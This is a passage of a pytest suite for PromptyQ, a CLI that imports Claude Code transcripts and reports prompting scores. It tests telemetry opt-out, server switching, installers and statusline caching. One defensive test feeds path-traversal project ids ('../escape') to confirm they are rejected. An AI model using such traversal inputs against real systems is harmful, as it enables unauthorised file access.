        "_http_post_json",
        lambda url, payload, *, timeout=5.0, token=None: (0, None, "network unreachable"),
    )
    res_off = bootstrap_app.run_bootstrap(
        server_url="https://promptyq.example.com",
        install_method="dmg",
        home_dir=isolated_env,
        start_tailer=False,
    )
    assert res_off["anonymous_auth"]["authenticated"] is False
    cfg_off = load_config()
    assert cfg_off.get("server_url") == "https://promptyq.example.com"
    assert isinstance(cfg_off.get("device_id"), str) and len(cfg_off["device_id"]) >= 8
    assert not cfg_off.get("api_token")

    # Even if _http_post_json raises outright, bootstrap_app.main exits 0 cleanly
    def _boom(*args, **kwargs):
        raise RuntimeError("simulated offline crash")

    monkeypatch.setattr(cli, "_http_post_json", _boom)
    assert bootstrap_app.main(["--server", "https://promptyq.example.com", "--home-dir", str(isolated_env), "--no-tailer"]) == 0


def test_telemetry_cli_subcommands_and_env_override(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    monkeypatch.delenv("PROMPTYQ_TELEMETRY", raising=False)

    # Default status is enabled
    assert cli.main(["telemetry", "status", "--json"]) == 0
    s0 = json.loads(capsys.readouterr().out)
    assert s0["action"] == "status"
    assert s0["effective_enabled"] is True

    # `pq telemetry off` persists opt-out
    assert cli.main(["telemetry", "off"]) == 0
    out_off = capsys.readouterr().out
    assert "disabled" in out_off.lower()
    assert cli.main(["telemetry", "status", "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["effective_enabled"] is False

    # `pq telemetry on` re-enables
    assert cli.main(["telemetry", "on"]) == 0
    out_on = capsys.readouterr().out
    assert "enabled" in out_on.lower()
    assert cli.main(["telemetry", "status", "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["effective_enabled"] is True

    # PROMPTYQ_TELEMETRY=0 overrides config=on and strips telemetry metadata from ensure_anonymous_auth
    posted: List[Dict[str, Any]] = []
    monkeypatch.setattr(
        cli,
        "_http_post_json",
        lambda url, payload, *, timeout=5.0, token=None: (
            posted.append(dict(payload)) or (200, {"token": "pq_tok_env_0", "user_id": "anon_env_0"}, None)
        ),
    )
    monkeypatch.setenv("PROMPTYQ_TELEMETRY", "0")
    assert cli.main(["telemetry", "status", "--json"]) == 0
    s_env = json.loads(capsys.readouterr().out)
    assert s_env["effective_enabled"] is False
    assert s_env["env_override"] == "0"

    res = cli.ensure_anonymous_auth("https://promptyq.example.com", {}, install_method="cli", save=False)
    assert res["status"] == "provisioned"
    assert res["telemetry_sent"] is False
    assert len(posted) == 1
    assert set(posted[0].keys()) == {"device_id", "set_cookie"}


def test_pq_init_default_hosted_url_vs_local_flag(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    posted_urls: List[str] = []
    monkeypatch.setattr(
        cli,
        "_http_post_json",
        lambda url, payload, *, timeout=5.0, token=None: (
            posted_urls.append(url) or (200, {"token": "pq_tok_hosted", "user_id": "anon_hosted"}, None)
        ),
    )

    # Default `pq init` targets the hosted beta server
    assert cli.DEFAULT_HOSTED_SERVER_URL == "https://v3.92-5-14-65.sslip.io"
    assert cli.main(["init", "--home-dir", str(isolated_env), "--json"]) == 0
    hosted = json.loads(capsys.readouterr().out)
    assert hosted["server_url"] == "https://v3.92-5-14-65.sslip.io"
    assert hosted["anonymous_auth"]["status"] == "provisioned"
    assert posted_urls == ["https://v3.92-5-14-65.sslip.io/api/v3/auth/anonymous"]

    # `pq init --local` switches to loopback 127.0.0.1:8765 and skips anonymous auth
    posted_urls.clear()
    assert cli.main(["init", "--local", "--home-dir", str(isolated_env), "--json"]) == 0
    local = json.loads(capsys.readouterr().out)
    assert local["server_url"] == "http://127.0.0.1:8765"
    assert local["anonymous_auth"]["status"] == "skipped_local"
    assert posted_urls == []

    # Insecure remote plain HTTP URL is refused
    assert cli.main(["init", "--server", "http://remote.example.com", "--home-dir", str(isolated_env)]) == 2
    capsys.readouterr()


# --------------------------------------------------------------------------------------
# 8. Windows `install.ps1`, Cross-OS `pq score`, and macOS Swift Cache-Busting
# --------------------------------------------------------------------------------------

def test_windows_install_ps1_ps51_compatible_and_features() -> None:
    import re

    repo_root = Path(__file__).resolve().parent.parent
    ps1_path = repo_root / "install.ps1"
    assert ps1_path.is_file(), "install.ps1 must exist at repo root"
    text = ps1_path.read_text(encoding="utf-8")

    # Defaults to hosted beta server
    assert 'https://v3.92-5-14-65.sslip.io' in text

    # Supports -Server, -Local, -Uninstall, -Purge parameters
    for param in ("[string]$Server", "[switch]$Local", "[switch]$Uninstall", "[switch]$Purge"):
        assert param in text, f"Missing parameter {param} in install.ps1"

    # Creates pq.cmd and pq-run.cmd shims
    assert "pq.cmd" in text
    assert "pq-run.cmd" in text
    assert "promptyq_client.cli" in text
    assert "promptyq_client.pq_run" in text

    # PowerShell 5.1 compatibility: strip string literals & comments, then assert zero && or || pipeline chainers
    stripped_lines: List[str] = []
    in_block_comment = False
    in_here_string = False
    for raw_line in text.splitlines():
        line = raw_line
        if in_block_comment:
            if "#>" in line:
                in_block_comment = False
            continue
        if line.strip().startswith("<#"):
            in_block_comment = True
            continue
        if in_here_string:
            if line.strip() in ('"@', "'@"):
                in_here_string = False
            continue
        if line.rstrip().endswith('@"') or line.rstrip().endswith("@'"):
            in_here_string = True
            continue
        # Remove quoted strings before checking operators
        no_strings = re.sub(r'"(?:``|\\"|[^"])*"', '""', line)
        no_strings = re.sub(r"'(?:''|[^'])*'", "''", no_strings)
        no_comments = no_strings.split("#", 1)[0]
        stripped_lines.append(no_comments)

    code_only = "\n".join(stripped_lines)
    assert "&&" not in code_only, "PowerShell 5.1 does not support && pipeline chain operator"
    assert "||" not in code_only, "PowerShell 5.1 does not support || pipeline chain operator"


def test_pq_score_json_formatted_polluted_and_cp1252_ascii_fallback(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    sample_payload: Dict[str, Any] = {
        "project": {"id": "proj-score-1", "name": "payments-api", "agent": "Claude Code", "branch": "feat/all-os"},
        "coach_view": {
            "overall_score": 86,
            "overall_delta": 5,
            "efficiency_score": 79,
            "waste_pct": 14,
            "kv_cache_hit_pct": 83,
            "tokens_saved": 12400,
            "prompts_total": 11,
            "prompts_today": 3,
            "window_days": 7,
            "categories": [
                {"key": "prompt_clarity", "label": "Prompt Clarity", "score": 88},
                {"key": "plan_scope", "label": "Plan & Scope", "score": 82},
                {"key": "testing_debug", "label": "Testing & Debug", "score": 90},
                {"key": "security_quality", "label": "Security & Quality", "score": 85},
                {"key": "token_context", "label": "Token & Context", "score": 74},
            ],
            "thread_health": {
                "status": "polluted",
                "context_polluted": True,
                "alert": "3-turn retry loop on auth.py — compact recommended.",
                "action_cmd": "/compact",
                "avg_turns_to_green": 1.8,
            },
            "next_focus": {"text": "Add explicit edge-case test before refactoring."},
        },
        "tokens": {"kv_cache_hit_pct": 83, "pq_run_tokens_saved": 12400},
        "mastery": {"assisted_pct": 84, "indep_pct": 71, "survival_14d_pct": 93},
        "active_domains": [
            {"pack_id": "auth", "name": "Auth & Sessions", "gap_count": 1},
            {"pack_id": "sql", "name": "SQL & Persistence", "gap_count": 0},
        ],
    }

    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=6.0, token=None: (200, sample_payload, None),
    )

    # 1) --json mode returns raw payload
    rc_json = cli.main(["score", "--server", "https://promptyq.example.com", "--project", "proj-score-1", "--json"])
    assert rc_json == 0
    parsed = json.loads(capsys.readouterr().out)
    assert parsed["project"]["name"] == "payments-api"
    assert parsed["coach_view"]["overall_score"] == 86
    assert parsed["coach_view"]["thread_health"]["status"] == "polluted"

    # 2) Formatted UTF-8 terminal summary includes Craft Score, Efficiency, 5 Core Habits, Project Mastery, Active Domains, Context Polluted alert
    rc_fmt = cli.main(["score", "--server", "https://promptyq.example.com", "--project", "proj-score-1"])
    assert rc_fmt == 0
    out_fmt = capsys.readouterr().out
    for expected in (
        "PromptyQ Score",
        "payments-api",
        "CONTEXT POLLUTED",
        "3-turn retry loop on auth.py",
        "/compact",
        "Craft Score",
        "86/100 (+5)",
        "Efficiency",
        "79/100",
        "waste 14%",
        "cache 83%",
        "5 Core Habits",
        "Prompt Clarity",
        "Plan & Scope",
        "Testing & Debug",
        "Security & Quality",
        "Token & Context",
        "Project Mastery",
        "AI-Assisted:",
        "84%",
        "Verified Solo:",
        "71%",
        "14d Survival:",
        "93%",
        "Turns to Green:",
        "1.8",
        "Active Domains:",
        "Auth & Sessions (1 gap)",
        "SQL & Persistence",
        "Next Focus:",
    ):
        assert expected in out_fmt, f"Missing {expected!r} in `pq score` output:\n{out_fmt}"

    # 3) Pure ASCII fallback when stdout encoding is cp1252 (legacy Windows CMD)
    class _Cp1252Stdout(io.StringIO):
        encoding = "cp1252"

    fake_stdout = _Cp1252Stdout()
    monkeypatch.setattr(sys, "stdout", fake_stdout)
    assert cli._use_ascii_symbols() is True
    rc_ascii = cli.main(["score", "--server", "https://promptyq.example.com", "--project", "proj-score-1"])
    assert rc_ascii == 0
    ascii_out = fake_stdout.getvalue()
    assert ascii_out.isascii(), f"Expected pure ASCII output under cp1252, got non-ASCII chars in:\n{ascii_out}"
    assert "[!] CONTEXT POLLUTED:" in ascii_out
    assert "Craft Score" in ascii_out
    assert "Prompt Clarity" in ascii_out
    assert "Project Mastery" in ascii_out
    assert "#" in ascii_out


def test_macos_mini_swift_user_agent_cache_clear_and_claude_charcoal() -> None:
    repo_root = Path(__file__).resolve().parent.parent
    swift_path = repo_root / "macos-mini" / "Sources" / "main.swift"
    assert swift_path.is_file()
    src = swift_path.read_text(encoding="utf-8")

    # Sets PromptyQMini/<version> user agent / version
    assert f'applicationNameForUserAgent = "PromptyQMini/{__version__}"' in src
    assert f'defaultVersion = "{__version__}"' in src

    # Clears WKWebView disk and memory caches
    assert "WKWebsiteDataTypeDiskCache" in src
    assert "WKWebsiteDataTypeMemoryCache" in src
    assert "WKWebsiteDataStore.default().removeData" in src

    # Ignores local cache data when loading
    assert ".reloadIgnoringLocalCacheData" in src

    # Claude Code warm charcoal dark (#1a1918 -> 26, 25, 24) & warm parchment light (#f5f4ef)
    assert "srgbRed: 26.0 / 255.0" in src
    assert "green: 25.0 / 255.0" in src
    assert "blue: 24.0 / 255.0" in src
    assert "underPageBackgroundColor" in src
    assert "#1a1918" in src
    assert "#d97757" in src
    assert "#c96442" in src
    assert "#f5f4ef" in src
    assert "srgbRed: 11.0 / 255.0" not in src
    assert "#0b1120" not in src.lower()
    assert "rgba(11, 17, 32" not in src


# --------------------------------------------------------------------------------------
# 9. v3.3.2: 7d Auto-Import, Server-Switch Offset Reset, Live Statusline, install.sh & SPDX
# --------------------------------------------------------------------------------------

def test_pq_enable_auto_imports_7d_vs_fresh_and_all_history(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    import os
    import time
    from promptyq_client import pq_tailer

    def _setup_case(name: str) -> tuple[Path, Path, Path, Path]:
        home = tmp_path / f"home_{name}"
        pq_home = home / ".promptyq"
        home.mkdir(parents=True)
        repo = tmp_path / f"repo_{name}"
        repo.mkdir()

        claude_proj = home / ".claude" / "projects" / f"proj-{name}"
        claude_proj.mkdir(parents=True)

        recent_file = claude_proj / "recent-sess.jsonl"
        recent_records = [
            {
                "type": "user",
                "sessionId": f"recent-sess-{name}",
                "cwd": str(repo),
                "timestamp": "2026-12-23T10:00:00Z",
                "message": {"role": "user", "content": "Fix recent login timeout bug"},
            },
            {
                "type": "assistant",
                "sessionId": f"recent-sess-{name}",
                "cwd": str(repo),
                "timestamp": "2026-12-23T10:00:05Z",
                "message": {
                    "id": f"msg-recent-{name}",
                    "model": "claude-sonnet-4-5",
                    "usage": {"input_tokens": 120, "output_tokens": 45, "cache_read_input_tokens": 60},
                    "content": [{"type": "text", "text": "Fixed login timeout cleanly."}],
                },
            },
        ]
        recent_file.write_text(
            "\n".join(json.dumps(r) for r in recent_records) + "\n", encoding="utf-8"
        )

        old_file = claude_proj / "old-sess.jsonl"
        old_records = [
            {
                "type": "user",
                "sessionId": f"old-sess-{name}",
                "cwd": str(repo),
                "timestamp": "2026-12-01T10:00:00Z",
                "message": {"role": "user", "content": "Ancient 20d prompt should be skipped in 7d mode"},
            },
            {
                "type": "assistant",
                "sessionId": f"old-sess-{name}",
                "cwd": str(repo),
                "timestamp": "2026-12-01T10:00:05Z",
                "message": {
                    "id": f"msg-old-{name}",
                    "model": "claude-sonnet-4-5",
                    "usage": {"input_tokens": 90, "output_tokens": 30, "cache_read_input_tokens": 20},
                    "content": [{"type": "text", "text": "Handled 20 days ago."}],
                },
            },
        ]
        old_file.write_text(
            "\n".join(json.dumps(r) for r in old_records) + "\n", encoding="utf-8"
        )
        old_ts = time.time() - 20.0 * 86400.0
        os.utime(old_file, (old_ts, old_ts))

        monkeypatch.setenv("HOME", str(home))
        monkeypatch.setenv("PROMPTYQ_HOME", str(pq_home))
        monkeypatch.setenv("PROMPTYQ_SERVER_URL", "https://unreachable.promptyq.test")
        monkeypatch.setenv("NO_COLOR", "1")
        return home, repo, recent_file, old_file

    flush_attempts: List[str] = []

    def _unreachable_flush(spool, **kwargs):
        flush_attempts.append(str(kwargs.get("endpoint") or "default"))
        raise ConnectionRefusedError("simulated unreachable server")

    monkeypatch.setattr(pq_tailer, "flush_spool", _unreachable_flush)
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=2.0, token=None: (0, None, "connection refused"),
    )

    # 1) Default `pq enable --json` -> 14d mode: ingests recent, bookmarks 20d old, attempts flush without crashing
    home_14d, repo_14d, recent_14d, old_14d = _setup_case("14d")
    rc_14d = cli.main(["enable", str(repo_14d), "--home-dir", str(home_14d), "--json"])
    assert rc_14d == 0
    out_14d = json.loads(capsys.readouterr().out)
    assert out_14d["history_mode"] == "14d"
    assert out_14d["import_history"] is False
    assert out_14d["events_ingested"] > 0
    assert out_14d["bookmarked_files"] == 1
    assert out_14d["events_flushed"] == 0
    assert len(flush_attempts) == 1

    spool_14d = SpoolDB(home_14d / ".promptyq" / "spool.sqlite3")
    events_14d = spool_14d.fetch_events(limit=100)
    dumped_14d = json.dumps(events_14d)
    assert "recent-sess-14d" in dumped_14d
    assert "old-sess-14d" not in dumped_14d
    assert "Ancient 20d prompt" not in dumped_14d

    odb_14d = TailerOffsetDB(home_14d / ".promptyq" / "tailer_offsets.sqlite3")
    old_cp_14d = odb_14d.get_checkpoint(old_14d)
    assert old_cp_14d is not None
    assert int(old_cp_14d["byte_offset"]) == old_14d.stat().st_size
    recent_cp_14d = odb_14d.get_checkpoint(recent_14d)
    assert recent_cp_14d is not None
    assert int(recent_cp_14d["byte_offset"]) == recent_14d.stat().st_size

    # 2) `pq enable --fresh --json` -> 0 events ingested, both files bookmarked at EOF
    flush_attempts.clear()
    home_fresh, repo_fresh, recent_fresh, old_fresh = _setup_case("fresh")
    rc_fresh = cli.main(["enable", str(repo_fresh), "--fresh", "--home-dir", str(home_fresh), "--json"])
    assert rc_fresh == 0
    out_fresh = json.loads(capsys.readouterr().out)
    assert out_fresh["history_mode"] == "fresh"
    assert out_fresh["import_history"] is False
    assert out_fresh["events_ingested"] == 0
    assert out_fresh["bookmarked_files"] == 2
    assert flush_attempts == []

    spool_fresh = SpoolDB(home_fresh / ".promptyq" / "spool.sqlite3")
    assert spool_fresh.pending_event_count() == 0
    odb_fresh = TailerOffsetDB(home_fresh / ".promptyq" / "tailer_offsets.sqlite3")
    for tf in (recent_fresh, old_fresh):
        cp = odb_fresh.get_checkpoint(tf)
        assert cp is not None
        assert int(cp["byte_offset"]) == tf.stat().st_size

    # 3) `pq enable --import-history --json` -> ingests BOTH recent and 20-day-old transcripts
    flush_attempts.clear()
    home_all, repo_all, recent_all, old_all = _setup_case("all")
    rc_all = cli.main(["enable", str(repo_all), "--import-history", "--home-dir", str(home_all), "--json"])
    assert rc_all == 0
    out_all = json.loads(capsys.readouterr().out)
    assert out_all["history_mode"] == "all"
    assert out_all["import_history"] is True
    assert out_all["bookmarked_files"] == 0
    assert out_all["events_ingested"] >= 4
    assert len(flush_attempts) == 1

    spool_all = SpoolDB(home_all / ".promptyq" / "spool.sqlite3")
    dumped_all = json.dumps(spool_all.fetch_events(limit=100))
    assert "recent-sess-all" in dumped_all
    assert "old-sess-all" in dumped_all
    assert "Ancient 20d prompt" in dumped_all


def test_tailer_offset_db_sync_server_url_clears_on_server_switch(
    isolated_env: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    import sqlite3

    db_path = tmp_path / "sync_offsets.sqlite3"
    odb = TailerOffsetDB(db_path)

    dummy_file = tmp_path / "session.jsonl"
    dummy_file.write_text('{"type": "user"}\n', encoding="utf-8")
    odb.save_checkpoint(
        dummy_file,
        agent="claude",
        inode=12345,
        byte_offset=17,
        file_size=17,
        mtime_ns=999,
        state={"project_id": "proj-1", "session_id": "s1"},
    )
    _, _, is_new_initial = odb.update_message_usage(
        "claude",
        "s1",
        "msg-1",
        {"input_tokens": 100, "output_tokens": 50},
    )
    assert is_new_initial is True

    # Initial record returns False and preserves offsets/usage
    assert odb.sync_server_url("http://127.0.0.1:8765") is False
    assert odb.get_checkpoint(dummy_file) is not None

    # Repeat call (including trailing slash normalization) returns False and preserves offsets/usage
    assert odb.sync_server_url("http://127.0.0.1:8765/") is False
    assert odb.get_checkpoint(dummy_file) is not None
    with sqlite3.connect(db_path) as conn:
        assert conn.execute("SELECT COUNT(*) FROM file_offsets").fetchone()[0] == 1
        assert conn.execute("SELECT COUNT(*) FROM seen_message_usage").fetchone()[0] == 1

    # Switching server URL returns True and clears file_offsets + seen_message_usage
    assert odb.sync_server_url("https://v3.92-5-14-65.sslip.io") is True
    assert odb.get_checkpoint(dummy_file) is None
    with sqlite3.connect(db_path) as conn:
        assert conn.execute("SELECT COUNT(*) FROM file_offsets").fetchone()[0] == 0
        assert conn.execute("SELECT COUNT(*) FROM seen_message_usage").fetchone()[0] == 0
        meta_val = conn.execute("SELECT value FROM meta WHERE key = 'server_url'").fetchone()[0]
        assert meta_val == "https://v3.92-5-14-65.sslip.io"

    # Subsequent call with same HTTPS URL returns False
    assert odb.sync_server_url("https://v3.92-5-14-65.sslip.io") is False

    # Regression #1: RFC 3986 scheme/host case normalization + trailing slash preserves offsets/usage
    odb.save_checkpoint(
        dummy_file,
        agent="claude",
        inode=12345,
        byte_offset=17,
        file_size=17,
        mtime_ns=999,
        state={"project_id": "proj-1", "session_id": "s1"},
    )
    odb.update_message_usage("claude", "s1", "msg-case", {"input_tokens": 25, "output_tokens": 10})
    upper_url = cli.DEFAULT_HOSTED_SERVER_URL.upper() + "/"
    assert odb.sync_server_url(upper_url) is False
    assert odb.get_checkpoint(dummy_file) is not None
    with sqlite3.connect(db_path) as conn:
        assert conn.execute("SELECT COUNT(*) FROM file_offsets").fetchone()[0] == 1
        assert conn.execute("SELECT COUNT(*) FROM seen_message_usage").fetchone()[0] == 1

    # Regression #2: Empty or whitespace stored meta['server_url'] updates in place (False) without wiping offsets
    for blank_val in ("", "   \t\n  "):
        with sqlite3.connect(db_path) as conn:
            conn.execute("UPDATE meta SET value = ? WHERE key = 'server_url'", (blank_val,))
            conn.commit()
        assert odb.sync_server_url("https://v3.92-5-14-65.sslip.io") is False
        assert odb.get_checkpoint(dummy_file) is not None
        with sqlite3.connect(db_path) as conn:
            assert conn.execute("SELECT COUNT(*) FROM file_offsets").fetchone()[0] == 1
            assert conn.execute("SELECT COUNT(*) FROM seen_message_usage").fetchone()[0] == 1
            assert (
                conn.execute("SELECT value FROM meta WHERE key = 'server_url'").fetchone()[0]
                == "https://v3.92-5-14-65.sslip.io"
            )

    # CLI integration: `pq init --server https://...` triggers sync_server_url automatically when switching from loopback
    monkeypatch.setattr(
        cli,
        "_http_post_json",
        lambda url, payload, *, timeout=5.0, token=None, extra_headers=None: (
            200,
            {"token": "pq_tok_switch", "user_id": "anon_switch"},
            None,
        ),
    )
    assert cli.main(["init", "--local", "--home-dir", str(isolated_env), "--json"]) == 0
    capsys.readouterr()

    cli_odb_path = isolated_env / ".promptyq" / "tailer_offsets.sqlite3"
    cli_odb = TailerOffsetDB(cli_odb_path)
    cli_odb.save_checkpoint(
        dummy_file,
        agent="claude",
        inode=67890,
        byte_offset=17,
        file_size=17,
        mtime_ns=1000,
        state={"project_id": "proj-cli", "session_id": "s-cli"},
    )
    cli_odb.update_message_usage("claude", "s-cli", "m-cli", {"input_tokens": 50, "output_tokens": 10})
    assert cli_odb.get_checkpoint(dummy_file) is not None

    assert (
        cli.main(
            [
                "init",
                "--server",
                "https://v3.92-5-14-65.sslip.io",
                "--home-dir",
                str(isolated_env),
                "--json",
            ]
        )
        == 0
    )
    capsys.readouterr()

    assert cli_odb.get_checkpoint(dummy_file) is None
    with sqlite3.connect(cli_odb_path) as conn:
        assert conn.execute("SELECT COUNT(*) FROM file_offsets").fetchone()[0] == 0
        assert conn.execute("SELECT COUNT(*) FROM seen_message_usage").fetchone()[0] == 0
        assert (
            conn.execute("SELECT value FROM meta WHERE key = 'server_url'").fetchone()[0]
            == "https://v3.92-5-14-65.sslip.io"
        )


def test_pq_statusline_live_compact_detail_cache_permissions_and_fast_fallback(
    isolated_env: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    repo = tmp_path / "statusline-repo"
    repo.mkdir()
    entry = enable_project(repo, home_dir=isolated_env)
    pid = entry["id"]

    # Reject path traversal project ids in _score_cache_path
    assert cli._score_cache_path("../escape", home_dir=isolated_env) is None
    assert cli._score_cache_path("..", home_dir=isolated_env) is None

    def _make_score_payload(
        *,
        status: str = "clean",
        polluted: bool = False,
        turns: float = 1.5,
    ) -> Dict[str, Any]:
        return {
            "project": {"id": pid, "name": "statusline-repo", "path": "/Users/alice/secret/statusline-repo"},
            "api_token": "pq_secret_token_never_persist",
            "token": "bearer_secret_never_persist",
            "prompts": [{"text": "SECRET_USER_PROMPT_MUST_NOT_APPEAR"}],
            "file_paths": ["/Users/alice/secret/statusline-repo/auth.py"],
            "coach_view": {
                "overall_score": 84,
                "efficiency_score": 78,
                "kv_cache_hit_pct": 91,
                "waste_pct": 12,
                "categories": [
                    {"key": "prompt_clarity", "label": "Prompt Clarity", "score": 88},
                    {"key": "plan_scope", "label": "Plan & Scope", "score": 82},
                    {"key": "testing_debug", "label": "Testing & Debug", "score": 90},
                    {"key": "security_quality", "label": "Security & Quality", "score": 85},
                    {"key": "token_context", "label": "Token & Context", "score": 74},
                ],
                "thread_health": {
                    "status": status,
                    "context_polluted": polluted,
                    "alert": "Secret alert mentioning /Users/alice/secret/auth.py",
                    "avg_turns_to_green": turns,
                },
                "next_focus": {"text": "Secret next focus instruction"},
            },
            "mastery": {"assisted_pct": 85, "indep_pct": 72, "survival_14d_pct": 94},
        }

    # 1) `_save_score_cache` writes 0600 JSON with ONLY compact numeric summary fields
    cache_path = cli._save_score_cache(pid, _make_score_payload(), home_dir=isolated_env)
    assert cache_path is not None and cache_path.is_file()
    assert stat.S_IMODE(cache_path.stat().st_mode) == 0o600
    assert stat.S_IMODE(cache_path.parent.stat().st_mode) == 0o700

    raw_cache = cache_path.read_text(encoding="utf-8")
    for forbidden in (
        "SECRET_USER_PROMPT_MUST_NOT_APPEAR",
        "pq_secret_token_never_persist",
        "bearer_secret_never_persist",
        "/Users/alice/secret",
        "Secret alert",
        "Secret next focus",
    ):
        assert forbidden not in raw_cache

    parsed_cache = json.loads(raw_cache)
    assert set(parsed_cache.keys()) == {
        "project_name",
        "overall_score",
        "efficiency_score",
        "kv_cache_hit_pct",
        "waste_pct",
        "thread_status",
        "context_polluted",
        "context_pct",
        "turns_to_green",
        "domain_gaps",
        "categories",
        "mastery",
        "updated_at",
    }

    # Ensure UTF-8 symbols for compact/detail checks
    monkeypatch.setattr(cli, "_use_ascii_symbols", lambda: False)

    # 2) `pq statusline` compact mode: clean, polluted (/compact), drifting, and turns_to_green
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env)]) == 0
    clean_out = capsys.readouterr().out.strip()
    assert len(clean_out.splitlines()) == 1
    for token_str in ("Craft 84", "Eff 78", "Cache 91%", "✓ clean", "1.5t"):
        assert token_str in clean_out, f"Expected {token_str!r} in {clean_out!r}"

    cli._save_score_cache(
        pid,
        _make_score_payload(status="polluted", polluted=True, turns=3.0),
        home_dir=isolated_env,
    )
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env)]) == 0
    polluted_out = capsys.readouterr().out.strip()
    assert "⚠ polluted (/compact)" in polluted_out
    assert "3t" in polluted_out

    cli._save_score_cache(
        pid,
        _make_score_payload(status="drifting", polluted=False, turns=2.2),
        home_dir=isolated_env,
    )
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env)]) == 0
    drifting_out = capsys.readouterr().out.strip()
    assert "⚠ drifting" in drifting_out
    assert "2.2t" in drifting_out

    # 3) `pq statusline --detail` prints 2 lines including all 5 Core Habits and Solo Mastery
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--detail"]) == 0
    detail_lines = capsys.readouterr().out.strip().splitlines()
    assert len(detail_lines) == 2
    assert "Craft 84/100" in detail_lines[0]
    assert "Eff 78/100" in detail_lines[0]
    assert "Cache 91%" in detail_lines[0]
    for habit_token in ("Clarity 88", "Plan 82", "Test 90", "Sec 85", "Context 74", "Solo 72%"):
        assert habit_token in detail_lines[1], f"Missing {habit_token!r} in {detail_lines[1]!r}"

    # 4) Cache-absent fallback: never blocks on network I/O, prints `ready` / `saved:`, and rate-limits background refresh
    cache_path.unlink()
    lock_path = cache_path.parent / f".{pid}.refresh.lock"
    lock_path.unlink(missing_ok=True)

    def _forbid_network(*args, **kwargs):
        raise AssertionError("pq statusline must never block on synchronous network I/O")

    spawns: List[List[str]] = []

    def _fake_popen(cmd, **kwargs):
        spawns.append(list(cmd))
        return object()

    monkeypatch.setattr(cli, "_http_get_json", _forbid_network)
    monkeypatch.setattr(cli.subprocess, "Popen", _fake_popen)
    monkeypatch.setenv("PROMPTYQ_SERVER_URL", "https://promptyq.example.com")
    monkeypatch.delenv("PROMPTYQ_SCORE_REFRESH_ACTIVE", raising=False)

    # First cache-absent call prints `ready` and spawns exactly 1 rate-limited refresh + writes lock file
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env)]) == 0
    ready_out = capsys.readouterr().out.strip()
    assert "ready" in ready_out
    assert len(spawns) == 1
    assert "--refresh-cache-only" in spawns[0]
    assert lock_path.is_file()

    # Immediate repeat call is rate-limited by lock file (no second subprocess spawned)
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env)]) == 0
    capsys.readouterr()
    assert len(spawns) == 1

    # Recursion guard env var blocks spawn even if lock file is absent
    lock_path.unlink(missing_ok=True)
    monkeypatch.setenv("PROMPTYQ_SCORE_REFRESH_ACTIVE", "1")
    assert cli._spawn_background_score_refresh(pid, home_dir=isolated_env) is False
    assert len(spawns) == 1

    # When local spool has saved tokens from pq-run, cache-absent fallback prints `saved:`
    from datetime import datetime, timezone
    from promptyq_client.pq_run import BucketAReceipt

    spool = SpoolDB(isolated_env / ".promptyq" / "spool.sqlite3")
    spool.record_receipt(
        BucketAReceipt(
            receipt_id="rcpt-statusline-1",
            created_at=datetime.now(timezone.utc).isoformat(),
            project_id=pid,
            project_name="statusline-repo",
            command="pytest -q",
            profile="pytest",
            exit_code=0,
            raw_bytes=20000,
            distilled_bytes=800,
            tokens_raw=5000,
            tokens_distilled=200,
            tokens_saved=4800,
            raw_sha256="a" * 64,
            distilled_sha256="b" * 64,
            raw_log_path=str(tmp_path / "raw.log"),
            duration_ms=42,
            signature_alg="hmac-sha256",
            signature="c" * 64,
        )
    )
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env)]) == 0
    saved_out = capsys.readouterr().out.strip()
    assert "saved:" in saved_out


def test_install_sh_ignores_stale_loopback_and_pyproject_spdx_clean(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import os
    import subprocess
    import warnings
    import setuptools.build_meta as build_meta

    repo_root = Path(__file__).resolve().parent.parent
    install_sh = repo_root / "install.sh"
    assert install_sh.is_file()

    def _run_install(case_name: str, existing_server_url: str | None, extra_args: List[str]) -> tuple[str, List[str]]:
        fake_home = tmp_path / f"inst_{case_name}"
        pq_home = fake_home / ".promptyq"
        venv_bin = pq_home / "venv" / "bin"
        venv_bin.mkdir(parents=True)

        # Stub venv executables so install.sh executes its real bash/python server-selection logic offline
        (venv_bin / "python").symlink_to(sys.executable)
        pip_stub = venv_bin / "pip"
        pip_stub.write_text("#!/usr/bin/env bash\nexit 0\n", encoding="utf-8")
        pip_stub.chmod(0o755)

        args_log = fake_home / "pq_args.log"
        pq_stub = venv_bin / "pq"
        pq_stub.write_text(
            f'#!/usr/bin/env bash\nprintf "%s\\n" "$@" > "{args_log}"\nexit 0\n',
            encoding="utf-8",
        )
        pq_stub.chmod(0o755)
        pq_run_stub = venv_bin / "pq-run"
        pq_run_stub.write_text("#!/usr/bin/env bash\nexit 0\n", encoding="utf-8")
        pq_run_stub.chmod(0o755)

        if existing_server_url is not None:
            (pq_home / "config.json").write_text(
                json.dumps({"server_url": existing_server_url}), encoding="utf-8"
            )

        env = dict(os.environ)
        env["HOME"] = str(fake_home)
        env.pop("PROMPTYQ_SERVER_URL", None)
        env.pop("PROMPTYQ_HOME", None)

        proc = subprocess.run(
            ["bash", str(install_sh), "--no-launch", "--no-app", *extra_args],
            env=env,
            capture_output=True,
